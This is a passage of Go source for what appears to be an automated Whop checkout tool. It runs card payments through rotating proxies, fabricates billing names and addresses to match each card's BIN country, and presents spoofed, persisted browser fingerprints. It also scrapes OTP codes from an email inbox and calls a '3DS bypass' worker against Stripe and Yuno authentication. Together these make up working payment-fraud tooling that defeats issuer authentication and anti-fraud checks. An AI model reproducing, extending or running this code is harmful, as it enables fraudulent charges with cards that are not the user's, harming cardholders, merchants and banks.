	wait := yunoTimeout(rc, rc.yunoVerifyWait, yunoDefaultVerify)
	every := yunoTimeout(rc, rc.yunoVerifyEvery, yunoDefaultEvery)
	deadline := time.Now().Add(wait)
	last := ""
	headers := map[string]string{
		"accept":  "application/json",
		"origin":  yunoCheckoutOrigin,
		"referer": yunoCheckoutOrigin + "/",
	}
	if cfg.CorrelationID != "" {
		headers["cko-correlation-id"] = cfg.CorrelationID
	}
	for {
		resp, err := rc.yunoDo(http.MethodGet, cfg.VerifyURL, headers, nil, httpTimeoutDefault, false)
		if err != nil {
			last = "verify error: " + err.Error()
			rc.r.debugf("CKO verify error: %s", truncRunes(err.Error(), 120))
		} else {
			last = strings.TrimSpace(resp.text)
			st.VerifyStatus = strconv.Itoa(resp.status)
			st.VerifyBody = truncRunes(last, 400)
			rc.r.debugf("CKO verify → HTTP %d body=%s", resp.status, truncRunes(strings.Join(strings.Fields(last), " "), 240))
			if ok, decided := verifyOutcome(resp.text, resp.status); decided {
				return ok, last
			}
		}
		if !time.Now().Before(deadline) {
			return false, last
		}
		sleepSec(every.Seconds())
	}
}

// verifyOutcome inspects a Checkout.com verify response body. It returns
// (approved, decided). Undecided means keep polling.
func verifyOutcome(body string, httpStatus int) (approved, decided bool) {
	var m map[string]any
	if err := json.Unmarshal([]byte(body), &m); err != nil {
		if httpStatus >= 400 {
			return false, true
		}
		return false, false
	}
	// Some versions wrap the payload in {"data": {...}} or {"result": {...}}.
	for _, wrap := range []string{"data", "result"} {
		if sub, ok := m[wrap].(map[string]any); ok && len(sub) > 0 {
			if s, ok := m["status"].(string); !ok || strings.EqualFold(s, "success") || s == "" {
				m = sub
				break
			}
		}
	}
	// Common shapes: {"status":"approved"|"succeeded"|"authenticated"|"success"},
	// {"transStatus":"Y"}, {"state":"completed","result":"Y"}, {"isFinal":true,...}.
	get := func(keys ...string) string {
		for _, k := range keys {
			if v := lower(m[k]); v != "" {
				return v
			}
		}
		return ""
	}
	status := get("status", "result", "transStatus", "authenticationStatus", "state")
	switch status {
	case "y", "a", "approved", "succeeded", "success", "authenticated", "complete", "completed", "passed":
		return true, true
	case "n", "r", "u", "c", "declined", "failed", "failure", "rejected", "error", "not_authenticated", "cancelled", "canceled":
		return false, true
	}
	// Some verify implementations return 200 {} with a final flag.
	if truthy(m["isFinal"]) || truthy(m["final"]) {
		if truthy(m["success"]) || truthy(m["approved"]) {
			return true, true
		}
		return false, true
	}
	if httpStatus >= 400 {
		return false, true
	}
	return false, false
}

// yunoSuccessResult follows the success_url/return chain (best-effort, bounded)
// when verify approved the authentication.
func (rc *runCtx) yunoSuccessResult(st *yuno3DSState, cfg ckoConfig) handlerResult {
	urls := []string{}
	if st.SuccessURL != "" {
		urls = append(urls, st.SuccessURL)
	}
	if cfg.SuccessURL != "" && cfg.SuccessURL != st.SuccessURL {
		urls = append(urls, cfg.SuccessURL)
	}
	// Prefer the callback's successUrl; Yuno's sdk-3ds redirect page carries
	// the final data.whop.com redirect in its `redirect-url` query param.
	for _, u := range urls {
		hops := rc.yunoFollowReturnChain(u)
		st.ReturnHops = hops
		if len(hops) > 0 {
			rc.r.debugf("3DS return chain: %s", truncRunes(strings.Join(hops, " → "), 600))
			break
		}
	}
	rc.r.debugf("3DS verify approved (verify=%s transStatus=%s) — waiting for Yuno/Whop final state", st.VerifyStatus, st.CResTransStatus)
	// Verify approved: Yuno/the Whop webhook finalise payment asynchronously.
	// A bounded poll records the final Yuno state on st; Yuno's final status
	// decides the outcome: approved/pending → handled (outer poll loop waits
	// for the Whop session to settle); declined → failed.
	rc.yunoWaitFinal(st.CheckoutSession, st.publicKey, yunoUA(rc))
	if yunoStatusIsFailure(st.FinalYunoStatus) {
		detail := "Yuno 3DS declined after verify: " + st.FinalYunoStatus
		if st.FinalTxCode != "" {
			detail += "/" + st.FinalTxCode
		}
		st.ChallengeDetail = detail
		rc.r.logDeclineRaw("yuno final "+st.FinalYunoStatus+"/"+st.FinalTxCode, st.VerifyBody)
		return handlerResult{terminal: true, kind: "failed", detail: detail}
	}
	return handlerResult{handled: true}
}

// yunoFollowReturnChain walks success_url → sdk-3ds.y.uno/redirect.html → data.whop.com
// (max yunoReturnHopLimit hops, no auto-redirect; parses the JS redirect page).
func (rc *runCtx) yunoFollowReturnChain(start string) []string {
	var hops []string
	cur := start
	for i := 0; i < yunoReturnHopLimit && cur != ""; i++ {
		resp, err := rc.yunoDo(http.MethodGet, cur, map[string]string{"accept": yunoBrowserAccept}, nil, httpTimeoutDefault, true)
		if err != nil {
			rc.r.debugf("return hop %d error: %s", i+1, truncRunes(err.Error(), 120))
			break
		}
		loc := resp.header.Get("Location")
		hops = append(hops, fmt.Sprintf("%d %s", resp.status, redactYunoTokenURL(cur))+locSuffix(loc))
		rc.r.debugf("return hop %d: %d %s%s", i+1, resp.status, truncRunes(redactYunoTokenURL(cur), 1000), locSuffix(loc))
		if resp.status >= 300 && resp.status < 400 && loc != "" {
			base, _ := url.Parse(cur)
			if ref, e := url.Parse(loc); e == nil {
				cur = base.ResolveReference(ref).String()
				continue
			}
		}
		// sdk-3ds.y.uno/redirect.html is a JS redirect page: redirect-url query param.
		// The inner redirect-url query (token, client_secret, ...) is never logged.
		if u, e := url.Parse(cur); e == nil && strings.EqualFold(strings.TrimSuffix(u.Hostname(), "."), "sdk-3ds.y.uno") {
			if nxt := u.Query().Get("redirect-url"); nxt != "" && nxt != cur {
				cur = nxt
				continue
			}
		}
		// A 200 body may also carry a meta refresh / location.href assignment.
		if m := reMetaRefresh.FindStringSubmatch(resp.text); m != nil && m[1] != cur {
			cur = strings.TrimSpace(m[1])
			continue
		}
		if m := reJSLocationAssign.FindStringSubmatch(resp.text); m != nil && m[1] != cur {
			cur = m[1]
			continue
		}
		break
	}
	return hops
}

func locSuffix(loc string) string {
	if loc == "" {
		return ""
	}
	return " -> " + redactYunoTokenURL(loc)
}

var (
	reMetaRefresh      = regexp.MustCompile(`(?i)<meta[^>]+http-equiv\s*=\s*["']?refresh["']?[^>]+content\s*=\s*["'][^"']*url\s*=\s*([^"';]+)["']`)
	reJSLocationAssign = regexp.MustCompile(`(?i)location\.(?:href|replace)\s*(?:=|\()\s*['"]([^'"]+)['"]`)
)

// yunoIsSensitiveQueryKey reports whether a URL query key can carry credentials.
// Session identifiers are not credentials and stay visible.
func yunoIsSensitiveQueryKey(k string) bool {
	lk := strings.ToLower(k)
	if lk == "session" || strings.HasSuffix(lk, "_session") || strings.HasSuffix(lk, "-session") {
		return false
	}
	if strings.Contains(lk, "secret") || strings.Contains(lk, "token") || strings.Contains(lk, "key") || strings.Contains(lk, "jwt") || strings.Contains(lk, "pass") || strings.Contains(lk, "auth") || strings.Contains(lk, "cred") || strings.Contains(lk, "signature") || strings.Contains(lk, "sig") {
		return true
	}
	return false
}

// redactYunoTokenURL strips sensitive query values from a URL for logging and
// for user-facing "open <url>" hints. Non-sensitive keys (session, the outer
// redirect-url wrapper) stay readable; nested URL values and fragments are
// redacted.
func redactYunoTokenURL(raw string) string {
	raw = strings.TrimSpace(raw)
	u, err := url.Parse(raw)
	if err != nil || !u.IsAbs() {
		return scrubCreds(truncRunes(raw, 1200))
	}
	if q := u.Query(); len(q) > 0 {
		changed := false
		for k, vs := range q {
			if len(vs) == 0 || vs[0] == "" || vs[0] == redactedPlaceholder {
				continue
			}
			lk := strings.ToLower(k)
			isWrapper := lk == "redirect-url" || lk == "redirect_url" || lk == "redirecturl" || lk == "success_url" || lk == "error_url" || lk == "return_url" || lk == "url"
			if isWrapper {
				if strings.Contains(vs[0], "://") {
					inner := redactYunoTokenURL(vs[0])
					if inner != vs[0] {
						q.Set(k, inner)
						changed = true
					}
				} else if strings.Contains(vs[0], "?") {
					q.Set(k, redactedPlaceholder)
					changed = true
				}
				continue
			}
			if yunoIsSensitiveQueryKey(lk) {
				q.Set(k, redactedPlaceholder)
				changed = true
			}
		}
		if changed {
			u.RawQuery = q.Encode()
		}
	}
	u.User = nil
	// Fragments sometimes mirror an inner URL/query (#access_token=..., #?token=...).
	if f := u.Fragment; f != "" {
		prefix := ""
		fragQ := f
		if i := strings.Index(f, "?"); i >= 0 {
			prefix = f[:i+1]
			fragQ = f[i+1:]
		}
		if len(fragQ) > 0 && strings.Contains(fragQ, "=") {
			if fq, ferr := url.ParseQuery(fragQ); ferr == nil {
				for k := range fq {
					if yunoIsSensitiveQueryKey(k) {
						fq.Set(k, redactedPlaceholder)
					}
				}
				u.Fragment = prefix + fq.Encode()
			}
		}
	}
	return scrubCreds(truncRunes(u.String(), 1200))
}

// yunoFinalApproved polls Yuno briefly for a final approved status, recording
// the final state on st. Returns true on SUCCEEDED/APPROVED.
func (rc *runCtx) yunoFinalApproved(st *yuno3DSState) bool {
	return rc.yunoWaitFinal(st.CheckoutSession, st.publicKey, yunoUA(rc))
}

// yunoWaitFinal polls Yuno payment until a final status or the bounded wait.
// Returns true when the payment succeeded/approved. State updates land on the
// runCtx's tracked yuno3DSState when present.
func (rc *runCtx) yunoWaitFinal(ycs, pubKey, ua string) bool {
	if ua == "" {
		ua = yunoUA(rc)
	}
	wait := yunoTimeout(rc, rc.yunoFinalWait, yunoDefaultFinalW)
	every := yunoTimeout(rc, rc.yunoFinalEvery, yunoDefaultFinalEv)
	deadline := time.Now().Add(wait)
	approved := false
	for {
		u := yunoAPIBase + "/v1/checkout/sessions/" + url.PathEscape(ycs) + "/payment"
		resp, err := rc.yunoDo(http.MethodGet, u, yunoAPIHeaders(pubKey, ua), nil, httpTimeoutDefault, false)
		if err == nil {
			d, _ := resp.jsonMap()
			status := strField(d, "status")
			sub := strField(d, "sub_status")
			tx := yunoTransactions(d)
			txCode := strField(tx, "response_code")
			approved = strings.EqualFold(status, "SUCCEEDED") || strings.EqualFold(status, "APPROVED")
			if rc.yuno != nil {
				rc.yuno.FinalYunoStatus = status
				rc.yuno.FinalYunoSub = sub
				rc.yuno.FinalTxCode = txCode
			}
			rc.r.debugf("Yuno final poll: HTTP %d status=%s/%s tx=%s", resp.status, status, sub, txCode)
			if approved || yunoStatusIsFailure(status) {
				return approved
			}
		} else {
			rc.r.debugf("Yuno final poll error: %s", truncRunes(err.Error(), 120))
		}
		if !time.Now().Before(deadline) {
			return approved
		}
		sleepSec(every.Seconds())
	}
}

// handleCompletePayment mirrors _handle_complete_payment (L6013-6162).
func (rc *runCtx) handleCompletePayment(poll *httpResp) handlerResult {
	data, ok := poll.jsonMap()
	if !ok {
		return handlerResult{}
	}
	action := lower(data["action"])
	nextAction := asMap(data["next_action"])
	naType := lower(nextAction["type"])
	// Direct redirect next_action (payment status poll or session poll):
	// Yuno hosted 3DS → full handler; any other redirect → report the URL.
	if naType == "redirect" {
		redirURL, isYuno := parseYunoRedirect(nextAction)
		if redirURL == "" {
			// No URL: leave it to the poll loop (next_action=redirect tail outcome).
			return handlerResult{}
		}
		if isYuno {
			rc.r.debugf("Redirect next_action → Yuno checkout %s", redactYunoTokenURL(redirURL))
			return rc.runYunoRedirect(redirURL)
		}
		rc.r.debugf("Redirect next_action (non-Yuno) → %s", redactYunoTokenURL(redirURL))
		return handlerResult{terminal: true, kind: "action", detail: "redirect required — open " + redactYunoTokenURL(redirURL)}
	}
	is3ds := naType == "complete" || naType == "authenticate" || naType == "upgrade_authentication" || action == "complete_payment"
	if !is3ds {
		return handlerResult{}
	}
	actionData := asMap(data["action_data"])
	clientSecret := firstStr(nextAction, "client_secret", "payment_client_secret")
	if clientSecret == "" {
		clientSecret = strField(actionData, "client_secret")
	}
	if clientSecret == "" || !strings.Contains(clientSecret, "_secret_") {
		return handlerResult{terminal: true, kind: "action", detail: "3DS: missing client_secret in next_action"}
	}
	tag := strings.SplitN(clientSecret, "_secret_", 2)[0]
	stripeHeaders := map[string]string{"accept": "application/json", "user-agent": rc.id.UserAgent}
	rc.r.debugf("3DS required → %s…", truncRunes(tag, 14))

	bypass := func(source, serverTID, secret, piTag, pk string) handlerResult {
		d := bypass3DSData{
			Source: source, ServerTID: serverTID, PK: pk, PIID: piTag, Secret: secret,
			UA: rc.id.UserAgent, Lang: rc.language, TZ: rc.browserTD,
		}
		if rc.cfg.Bypass3DS == nil {
			return handlerResult{terminal: true, kind: "failed", detail: "3DS bypass error: no 3DS bypass worker configured (stripe_co.bypass_3ds_co unavailable)"}
		}
		status, msg, err := rc.cfg.Bypass3DS(rc.ctx, d)
		if err != nil {
			rc.r.debugf("3DS bypass error: %s", truncRunes(err.Error(), 80))
			return handlerResult{terminal: true, kind: "failed", detail: "3DS bypass error: " + truncRunes(err.Error(), 200)}
		}
		rc.r.debugf("3DS bypass → %s: %s", status, truncRunes(msg, 80))
		switch status {
		case "charge":
			return handlerResult{handled: true}
		case "live":
			return handlerResult{handled: true}
		}
		if msg == "" {
			msg = "unknown"
		}
		return handlerResult{terminal: true, kind: "failed", detail: "3DS bypass failed: " + truncRunes(msg, 200)}
	}

	if strings.HasPrefix(tag, "pay_") {
		// ── Whop payment secret: resolve through the payment status API ──
		h := mergeHeaders(rc.baseHeaders, buildTelemetryHeaders(rc.build), rc.r.ch.passiveHeaders())
		stResp, err := rc.session.get(rc.ctx, orderedQuery(apiPayments+"/"+tag+"/status", "client_secret", clientSecret), h, httpTimeoutDefault)
		if err != nil {
			rc.r.debugf("3DS: payment status error: %s", truncRunes(err.Error(), 80))
			return handlerResult{terminal: true, kind: "action", detail: "3DS: payment status error: " + truncRunes(err.Error(), 200)}
		}
		payData := map[string]any{}
		if pd, ok := stResp.jsonMap(); ok {
			payData = pd
		}
		if stResp.status == 401 {
			return handlerResult{terminal: true, kind: "action", detail: "3DS: payment status unauthorized — " + truncRunes(stResp.text, 120)}
		}
		payStatus := lower(payData["status"])
		if payStatus == "" {
			rc.r.debugf("3DS: payment status = %d", stResp.status)
		} else {
			rc.r.debugf("3DS: payment status = %s", payStatus)
		}
		if payStatus == "succeeded" {
			rc.r.debugf("3DS: frictionless — already succeeded")
			return handlerResult{handled: true}
		}
		if payStatus == "canceled" || payStatus == "requires_confirmation" {
			errMap := asMap(payData["last_payment_error"])
			msg := firstStr(errMap, "message", "decline_code", "code")
			if msg == "" {
				msg = payStatus
			}
			rc.r.debugf("3DS: declined — %s", truncRunes(msg, 80))
			return handlerResult{terminal: true, kind: "failed", detail: truncRunes(msg, 300)}
		}
		if payStatus == "processing" {
			return handlerResult{handled: true}
		}
		// Redirect next_action on the payment (Yuno 3DS or other hosted page).
		if pa := asMap(payData["next_action"]); lower(pa["type"]) == "redirect" {
			redirURL, isYuno := parseYunoRedirect(pa)
			if redirURL == "" {
				return handlerResult{}
			}
			if isYuno {
				rc.r.debugf("3DS: payment next_action=redirect → Yuno %s", redactYunoTokenURL(redirURL))
				return rc.runYunoRedirect(redirURL)
			}
			rc.r.debugf("3DS: payment next_action=redirect (non-Yuno) → %s", redactYunoTokenURL(redirURL))
			return handlerResult{terminal: true, kind: "action", detail: "redirect required — open " + redactYunoTokenURL(redirURL)}
		}
		sdk := asMap(asMap(payData["next_action"])["use_stripe_sdk"])
		source := strField(sdk, "three_d_secure_2_source")
		serverTID := strField(sdk, "server_transaction_id")
		piTag := strField(sdk, "payment_intent_id")
		if piTag == "" {
			piTag = tag
		}
		pk := findPK(payData)
		if pk == "" {
			pk = rc.stripePK
		}
		if pk == "" {
			pk = findPK(data)
		}
		if pk == "" {
			if m := reStripePK.FindString(stResp.text + poll.text); m != "" {
				pk = m
			}
		}
		if pk != "" {
			rc.stripePK = pk
		}
		if source == "" || serverTID == "" {
			return handlerResult{terminal: true, kind: "action", detail: "3DS: payment requires_action without 3DS2 source — cannot bypass"}
		}
		rc.r.debugf("3DS: bypassing → source %s…", truncRunes(source, 12))
		res := bypass(source, serverTID, clientSecret, piTag, pk)
		return res
	}

	// ── Stripe PI secret: cross-check the PI, then bypass ────────────
	pk := findPK(data)
	if pk == "" {
		pk = rc.stripePK
	}
	if pk == "" {
		if m := reStripePK.FindString(poll.text); m != "" {
			pk = m
		}
	}
	if pk == "" {
		rc.r.debugf("3DS required — no publishable key found")
		return handlerResult{terminal: true, kind: "action", detail: "3DS required — no publishable key found"}
	}
	rc.stripePK = pk
	piURL := orderedQuery("https://api.stripe.com/v1/payment_intents/"+tag, "key", pk, "client_secret", clientSecret)
	piResp, err := plainDo(rc.ctx, rc.cfg.Proxy, http.MethodGet, piURL, stripeHeaders, nil, 30*time.Second)
	if err != nil {
		rc.r.debugf("3DS: PI fetch error: %s", truncRunes(err.Error(), 80))
		return handlerResult{terminal: true, kind: "action", detail: "3DS: PI fetch error: " + truncRunes(err.Error(), 200)}
	}
	piData, ok := piResp.jsonMap()
	if !ok {
		piData = map[string]any{}
	}
	piStatus := strField(piData, "status")
	rc.r.debugf("3DS: PI status = %s", piStatus)
	if piStatus == "succeeded" {
		rc.r.debugf("3DS: frictionless — PI already succeeded")
		return handlerResult{handled: true}
	}
	if piStatus == "requires_payment_method" {
		rc.r.debugf("3DS: card declined before 3DS")
		return handlerResult{terminal: true, kind: "failed", detail: "card declined before 3DS"}
	}
	if piStatus == "processing" {
		return handlerResult{handled: true}
	}
	if piStatus != "requires_action" {
		return handlerResult{terminal: true, kind: "action", detail: "3DS: unexpected PI status " + piStatus}
	}
	sdk := asMap(asMap(piData["next_action"])["use_stripe_sdk"])
	source := strField(sdk, "three_d_secure_2_source")
	serverTID := strField(sdk, "server_transaction_id")
	if source == "" || serverTID == "" {
		rc.r.debugf("3DS: requires_action but no 3DS2 source found")
		return handlerResult{terminal: true, kind: "action", detail: "3DS: requires_action but no 3DS2 source in PI response"}
	}
	rc.r.debugf("3DS: bypassing → source %s…", truncRunes(source, 12))
	return bypass(source, serverTID, clientSecret, tag, pk)
}

var reOTPCode = regexp.MustCompile(`\b(\d{6})\b`)

func extractOTPCode(text string) string {
	if m := reOTPCode.FindStringSubmatch(text); m != nil {
		return m[1]
	}
	return ""
}

// handle2FA mirrors _handle_2fa (L6173-6277).
func (rc *runCtx) handle2FA(poll *httpResp) handlerResult {
	data, ok := poll.jsonMap()
	if !ok {
		return handlerResult{}
	}
	action := lower(data["action"])
	nextAction := asMap(data["next_action"])
	naType := lower(nextAction["type"])
	isPhone := naType == "verify_phone"
	if action != "2fa" && !isPhone {
		return handlerResult{}
	}
	adata := asMap(data["action_data"])
	chType := lower(adata["type"])
	if chType == "" {
		if isPhone {
			chType = "sms"
		} else {
			chType = "email"
		}
	}
	_ = strField(adata, "phone_number") // phone_number is read by the reference but unused below.

	if rc.cfg.OTPFetcher == nil {
		rc.r.debugf("OTP required — no otp_fetcher wired")
		return handlerResult{terminal: true, kind: "action", detail: "OTP required (email) — no fetcher available"}
	}
	if chType == "totp" {
		rc.r.debugf("OTP: TOTP challenge — not solvable")
		return handlerResult{terminal: true, kind: "action", detail: "OTP: TOTP challenge (authenticator app) — cannot solve"}
	}
	if chType == "email" || !(isPhone && strField(adata, "phone_number") != "") {
		rc.r.debugf("OTP: email challenge → polling inbox…")
	}
	interval := envFloat("WP_2FA_INTERVAL", 1.5, 0.5, 5.0)
	deadline := time.Now().Add(120 * time.Second)
	otpCode := ""
	scanned := map[string]bool{}
	for time.Now().Before(deadline) {
		if otpCode != "" {
			break
		}
		msgs, err := rc.cfg.OTPFetcher(rc.cfg.Email)
		if err != nil {
			rc.r.debugf("OTP: inbox fetch error: %s", truncRunes(err.Error(), 80))
			msgs = nil
		}
		for _, m := range msgs {
			sender := strings.ToLower(m.From)
			subject := m.Subject
			if !strings.Contains(sender, "whop") && !strings.Contains(strings.ToLower(subject), "whop") {
				continue
			}
			mid := m.MessageID
			code := extractOTPCode(subject)
			if code == "" && mid != "" && !scanned[mid] && rc.cfg.OTPBodyFetcher != nil {
				scanned[mid] = true
				body, berr := rc.cfg.OTPBodyFetcher(mid)
				if berr == nil {
					code = extractOTPCode(body)
				}
			}
			if code != "" {
				otpCode = code
				break
			}
		}
		if otpCode == "" {
			sleepSec(interval)
		}
	}
	if otpCode == "" {
		rc.r.debugf("OTP: no code arrived in 120s")
		return handlerResult{terminal: true, kind: "failed", detail: "OTP: no code arrived within 120s"}
	}
	rc.r.debugf("OTP: code %s → submitting…", otpCode)
	field := "otp"
	if isPhone {
		field = "verify_phone_number"
	}
	h := mergeHeaders(rc.submitHeaders, buildTelemetryHeaders(rc.build))
	body := []byte(`{` + jcompact(field) + `:` + jcompact(otpCode) + `,"complete":true}`)
	cr, err := rc.session.patchRaw(rc.ctx, orderedQuery(rc.checkoutAPI, "client_secret", rc.sessionSecret), h, body, submitTimeout)
	if err != nil {
		rc.r.debugf("OTP submit failed: %s", truncRunes(err.Error(), 80))
		return handlerResult{terminal: true, kind: "failed", detail: "OTP submit failed: " + truncRunes(err.Error(), 200)}
	}
	rc.r.debugf("OTP submit → HTTP %d", cr.status)
	if cr.status < 200 || cr.status >= 300 {
		return handlerResult{terminal: true, kind: "failed", detail: fmt.Sprintf("OTP submit HTTP %d: %s", cr.status, truncRunes(cr.text, 160))}
	}
	return handlerResult{handled: true}
}

// ── runCheckout: the full flow ──────────────────────────────────────────────

func (r *whopRun) run(ctx context.Context, cfg *runConfig) (string, string) {
	cardNumber := cfg.Card.Number
	cardMonth := cfg.Card.Month
	cardYear := cfg.Card.Year
	cardCVC := cfg.Card.CVC
	email := cfg.Email
	flowStarted := time.Now()

	// Pre-flight the instrument itself: invalid PAN never leaves the host.
	if !luhnValid(cardNumber) {
		r.lineWarn("Card failed Luhn check — not submitting (card-testing signal)")
		r.logf("Card failed Luhn check — rejected locally")
		return "failed", "luhn_invalid · card number failed checksum — not submitted"
	}

	// ── 02 · BIN lookup ──
	r.section(2, "BIN LOOKUP")
	binInfo := cfg.Bin
	isDefaultBin := !binInfo.Valid()
	if isDefaultBin {
		r.logf("BIN lookup %s…", maskCard(cardNumber)[:6])
		binInfo = lookupBin(ctx, cardNumber)
	} else {
		r.debugf("BIN re-used from preflight (provider=%s country=%s)", binInfo.Provider, orDash(binInfo.Country))
	}
	r.bin = binInfo
	detected := binInfo.Country
	if detected != "" {
		var metaBits []string
		if s := strings.ToUpper(binInfo.Scheme); s != "" {
			metaBits = append(metaBits, s)
		}
		if t := strings.ToUpper(binInfo.Type); t != "" {
			metaBits = append(metaBits, t)
		}
		if binInfo.Bank != "" {
			metaBits = append(metaBits, binInfo.Bank)
		}
		meta := strings.Join(metaBits, " · ")
		r.lineOK("BIN", fmt.Sprintf("%s · %s (via %s)", detected, meta, orDash(binInfo.Provider)))
	} else {
		r.lineWarn("BIN lookup failed — defaulting billing country to US")
		r.logf("BIN lookup failed — defaulting to US")
	}
	r.debugf("BIN raw: country=%q bank=%q brand=%q type=%q scheme=%q provider=%q", binInfo.Country, binInfo.Bank, binInfo.Brand, binInfo.Type, binInfo.Scheme, binInfo.Provider)

	// ── 03 · Proxy & egress ──
	r.section(3, "PROXY & EGRESS")
	// Billing country is the card's BIN country when known; the egress country
	// never overrides it (it only informed proxy selection in preflight).
	billingCountry := authoritativeBillingCountry(detected)
	egress := cfg.Egress
	if egress == nil {
		eg := checkProxy(ctx, cfg.Proxy)
		egress = &eg
	}
	r.egress = egress
	if egress.ip != "" {
		how := "direct"
		if cfg.Proxy != nil {
			how = "proxy " + maskProxy(cfg.Proxy.String())
		}
		r.lineOK("Egress", fmt.Sprintf("%s (IP %s) via %s", orDash(egress.country), egress.ip, how))
		if detected != "" && egress.country != "" && egress.country != detected {
			r.lineWarn(fmt.Sprintf("Egress country %s differs from card BIN country %s — billing stays %s", egress.country, detected, detected))
		}
	} else {
		r.lineWarn("Egress lookup failed (" + orDash(egress.errMsg) + ") — billing uses BIN country " + billingCountry)
	}
	r.debugf("Proxy in use: %s (raw=%q)", maskProxy(proxyDisplay(cfg.Proxy, cfg.ProxyRaw)), maskProxy(cfg.ProxyRaw))

	country := billingCountry
	r.debugf("Billing country=%s (authoritative: card BIN country)", country)
	name := deriveNameFromEmail(email, country)
	addr := generateAddressForBIN(ctx, country, binInfo, cfg.Proxy)
	line1, line2 := addr.Line1, addr.Line2
	city, state, postal := addr.City, addr.State, addr.Postal
	_ = generatePhone(country, state) // computed like the reference; not sent in ctok

	defaults := countryDefaults[country]
	if defaults.timezone == "" {
		defaults = countryDefaults["US"]
	}
	timezone := defaults.timezone
	language := defaults.language
	browserTD, tzErr := jsTZOffset(timezone, defaults.tzEastMin)
	if tzErr != nil {
		return "failed", "timezone error: " + tzErr.Error()
	}
	langBase := strings.SplitN(language, "-", 2)[0]
	languages := []string{language, langBase}
	acceptLanguage := fmt.Sprintf("%s,%s;q=0.9", language, langBase)
	r.debugf("Locale: timezone=%s tzOffset=%s language=%s accept-language=%s", timezone, browserTD, language, acceptLanguage)

	// ── 04 · Identity & fingerprint ──
	r.section(4, "IDENTITY & FINGERPRINT")
	id := cfg.Identity
	if id == nil {
		if cfg.DeviceKey != "" && r.ids != nil {
			// Device isolation: reuse this key's persisted browser profile so
			// repeated runs present a consistent identity instead of a fresh
			// random fingerprint each time.
			id = r.ids.persistedIdentity(cfg.DeviceKey)
		} else {
			id = generateIdentity()
		}
	}
	if cfg.DeviceKey != "" {
		id.DeviceKey = cfg.DeviceKey
		if r.ids != nil {
			id.AnonymousID = r.ids.persistedAnonymousID(cfg.DeviceKey)
		}
	}
	alignIdentityWithTemplate(id)
	btElementID := uuid4()
	kindLabel := "desktop"
	if id.IsMobile {
		kindLabel = "mobile"
	}
	r.lineOK("UA", fmt.Sprintf("%s Chrome %s (%s)", kindLabel, chromeMajorFor(id), chromeFullFor(id)))
	r.debugf("Identity: UA=%q", id.UserAgent)
	r.debugf("Chrome profile: major=%s full=%s mobile=%v", chromeMajorFor(id), chromeFullFor(id), id.IsMobile)
	r.debugf("Client hints: sec-ch-ua=%q sec-ch-ua-mobile=%q sec-ch-ua-platform=%q sec-ch-dpr=%s", id.SecChUA, id.SecChUAMobile, id.SecChUAPlatform, pyFloatG(id.DevicePixelRatio))
	if id.SecChUAFullVersionList != "" {
		r.debugf("Client hints: sec-ch-ua-full-version-list=%q", id.SecChUAFullVersionList)
	}
	r.debugf("Screen: %dx%d avail=%dx%d dpr=%s colorDepth=%d inner=%dx%d", id.ScreenWidth, id.ScreenHeight, id.ScreenAvailWidth, id.ScreenAvailHeight, pyFloatG(id.DevicePixelRatio), id.ColorDepth, id.InnerWidth, id.InnerHeight)
	r.debugf("GPU: vendor=%q renderer=%q cpu=%d mem=%dGB touch=%d platform=%s uaPlatform=%s", id.WebGLVendor, id.WebGLRenderer, id.HardwareConcurrency, id.DeviceMemoryGB, id.MaxTouchPoints, id.Platform, id.UAPlatform)
	r.debugf("Fixed IDs: anonymous_id=%s sardine_dns_token=%s", id.AnonymousID, id.SardineDNSToken)

	// ── 05 · Billing profile ──
	r.section(5, "BILLING PROFILE")
	r.lineOK("Name", name)
	r.lineOK("Address", fmt.Sprintf("%s, %s, %s %s", line1, city, orDash(state), postal))
	if line2 != "" {
		r.debugf("Address line2=%q", line2)
	}
	r.debugf("Billing profile: email=%q name=%q country=%s line1=%q line2=%q city=%q state=%q postal=%q", email, name, country, line1, line2, city, state, postal)

	// Session client: shared cookie jar + default browser headers.
	sessionHeaders := map[string]string{
		"user-agent":         id.UserAgent,
		"accept-language":    acceptLanguage,
		"sec-ch-ua":          id.SecChUA,
		"sec-ch-ua-mobile":   id.SecChUAMobile,
		"sec-ch-ua-platform": id.SecChUAPlatform,
		"sec-ch-dpr":         pyFloatG(id.DevicePixelRatio),
	}
	if id.SecChUAFullVersionList != "" {
		sessionHeaders["sec-ch-ua-full-version-list"] = id.SecChUAFullVersionList
	}
	session := newWhopClient(cfg.Proxy, sessionHeaders, r.emit)
	session.debugf = r.debugf
	r.browserTZWest = browserTD

	// Affiliate query string survives on prime + product link.
	checkoutID := cfg.Checkout
	affiliateQS := ""
	if i := strings.Index(checkoutID, "?"); i >= 0 {
		aqs := checkoutID[i+1:]
		checkoutID = checkoutID[:i]
		affiliateQS = "?" + aqs
		val := aqs
		if j := strings.Index(aqs, "="); j >= 0 {
			val = aqs[j+1:]
		}
		r.logf("Affiliate ref → %s", val)
	}

	// Mount source.
	var mount map[string]any
	isLinkMount := false
	itemsMount := func(variant string) map[string]any {
		return map[string]any{"items": []map[string]any{{"variant": variant, "quantity": 1}}}
	}
	if strings.Contains(checkoutID, "/") {
		isLinkMount = true
		mount = map[string]any{
			"link":       "/" + strings.TrimLeft(checkoutID, "/") + affiliateQS,
			"page_route": "product",
		}
	} else if strings.HasPrefix(checkoutID, "ch_") {
		mount = map[string]any{"checkout_configuration": checkoutID}
	} else {
		mount = itemsMount(checkoutID)
	}

	// ── 06 · Checkout session ──
	r.section(6, "CHECKOUT SESSION")

	// Prime GET.
	entryURL := "https://whop.com/checkout/" + checkoutID + "/" + affiliateQS
	r.logf("Priming checkout page…")
	prime, err := session.get(ctx, entryURL, map[string]string{
		"accept":                    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
		"sec-fetch-dest":            "document",
		"sec-fetch-mode":            "navigate",
		"sec-fetch-site":            "none",
		"upgrade-insecure-requests": "1",
	}, httpTimeoutDefault)
	// One optional transport retry on the next healthy proxy if the initial
	// prime fails before any session exists (and the caller supplied a pool).
	if err != nil && cfg.RotateProxy != nil {
		if nextProxy := cfg.RotateProxy(cfg.Proxy); nextProxy != nil {
			r.lineWarn(fmt.Sprintf("Prime transport error on %s — rotating to next healthy proxy %s", maskProxy(proxyDisplay(cfg.Proxy, cfg.ProxyRaw)), maskProxy(nextProxy.String())))
			cfg.Proxy = nextProxy
			cfg.ProxyRaw = nextProxy.String()
			session = newWhopClient(cfg.Proxy, sessionHeaders, r.emit)
			session.debugf = r.debugf
			prime, err = session.get(ctx, entryURL, map[string]string{
